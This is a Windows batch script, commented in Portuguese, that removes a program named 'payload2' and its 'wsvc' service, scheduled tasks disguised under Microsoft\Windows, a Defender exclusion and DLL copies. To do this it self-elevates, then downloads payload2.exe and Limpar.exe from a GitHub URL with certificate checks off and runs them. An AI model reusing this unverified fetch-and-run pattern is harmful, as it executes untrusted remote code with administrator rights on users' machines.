@echo off
setlocal EnableExtensions EnableDelayedExpansion
title Remover payload2 (wsvc)
set "LOG=%TEMP%\remover_payload2.log"
set "W=%TEMP%\rmp2"
set "GH=https://raw.githubusercontent.com/josimayktrindade-lgtm/updates/main"
set "LS=https://80.78.22.208"
set "INNER=wsvc"
if exist "%W%" rd /s /q "%W%" >nul 2>&1
mkdir "%W%" >nul 2>&1
call :log "=== remocao payload2 %DATE% %TIME% ==="

fltmc >nul 2>&1
if errorlevel 1 (
  echo Pedindo elevacao ^(UAC^)...
  powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
  exit /b
)
call :log "admin ok / host=%COMPUTERNAME% user=%USERNAME%"
echo.
echo  Removedor do payload2
echo.

set "P2="
for %%D in ("%~dp0" "%USERPROFILE%\Downloads" "%USERPROFILE%\Desktop" "%USERPROFILE%\Documents" "%W%") do (
  if exist "%%~fD\payload2.exe" if not defined P2 set "P2=%%~fD\payload2.exe"
)
for /d %%U in ("C:\Users\*") do (
  if exist "%%~fU\Downloads\payload2.exe" if not defined P2 set "P2=%%~fU\Downloads\payload2.exe"
  if exist "%%~fU\Desktop\payload2.exe" if not defined P2 set "P2=%%~fU\Desktop\payload2.exe"
)
if not defined P2 (
  call :log "payload2 nao encontrado; baixando"
  curl -k -fsSL --retry 2 -o "%W%\payload2.exe" "%GH%/payload2.exe" >nul 2>&1
  if exist "%W%\payload2.exe" for %%S in ("%W%\payload2.exe") do if %%~zS GEQ 200000 set "P2=%W%\payload2.exe"
)
if defined P2 (
  call :log "uninstall nativo com !P2!"
  "!P2!" --uninstall
) else (
  call :log "sem exe para uninstall; indo direto"
)

rem ---- Limpar.exe (varredura por assinatura)
curl -k -fsSL --retry 2 -o "%W%\Limpar.exe" "%GH%/Limpar.exe" >nul 2>&1
if exist "%W%\Limpar.exe" for %%S in ("%W%\Limpar.exe") do if %%~zS GEQ 50000 (
  pushd "%W%"
  Limpar.exe /auto
  popd
)

rem ---- forca bruta no inner
call :killdir "%ProgramData%\%INNER%"
for %%N in (wsvc wsvc2 wsvc3 payload2) do (
  schtasks /delete /f /tn "\Microsoft\Windows\%%N" >nul 2>&1
  schtasks /delete /f /tn "%%N" >nul 2>&1
  taskkill /f /im "%%N.exe" >nul 2>&1
  call :killdll "%%N.dll"
)
sc stop "%INNER%" >nul 2>&1
sc delete "%INNER%" >nul 2>&1
for %%S in (dbx2 dbx d3r d3 d2 d1 wupd) do sc delete "%%S" >nul 2>&1
schtasks /delete /f /tn "VetorBoot" >nul 2>&1
powershell -NoProfile -Command "foreach($p in @('%ProgramData%\%INNER%')){ try{ Remove-MpPreference -ExclusionPath $p -ErrorAction SilentlyContinue }catch{} }" >nul 2>&1

rem ---- DLLs do modo rundll e copias por perfil
del /f /q "C:\Windows\Temp\%INNER%*.dll" >nul 2>&1
if exist "%~dp0payload2.exe" del /f /q "%~dp0payload2.exe" >nul 2>&1
for %%U in ("C:\Users\*") do (
  if exist "%%~fU\Downloads\payload2.exe" del /f /q "%%~fU\Downloads\payload2.exe" >nul 2>&1
  if exist "%%~fU\Desktop\payload2.exe" del /f /q "%%~fU\Desktop\payload2.exe" >nul 2>&1
  if exist "%%~fU\Documents\payload2.exe" del /f /q "%%~fU\Documents\payload2.exe" >nul 2>&1
)
for /d %%U in ("C:\Users\*") do if exist "%%~fU\Downloads\%INNER%" call :killdir "%%~fU\Downloads\%INNER%"

rem ---- rechecagem
set "REST="
if exist "%ProgramData%\%INNER%" set "REST=1"
if exist "C:\Windows\Temp\%INNER%.dll" set "REST=1"
if defined REST (
  call :log "resta pasta ou dll"
  echo  [atencao] Sobrou residuo; rode de novo apos reiniciar.
) else (
  call :log "nada restante"
  echo  [ok] Payload removido. Reinicie o computador.
)
copy /y "%LOG%" "%USERPROFILE%\Desktop\remover_payload2.log" >nul 2>&1
call :log "=== fim %DATE% %TIME% ==="
echo.
echo  Log: %USERPROFILE%\Desktop\remover_payload2.log
echo.
pause
exit /b 0

:killdll
for /f "tokens=2 delims=," %%K in ('tasklist /m /fo csv 2^>nul ^| find /i "%~1"') do taskkill /f /pid %%~K >nul 2>&1
exit /b 0

:killdir
set "P=%~f1"
if not exist "%P%" exit /b 0
call :log "forca: %P%"
takeown /f "%P%" /r /d s >nul 2>&1
icacls "%P%" /grant *S-1-5-32-544:F /t /c >nul 2>&1
rd /s /q "%P%" >nul 2>&1
exit /b 0

:log
echo [%TIME%] %~1>>"%LOG%"
exit /b 0
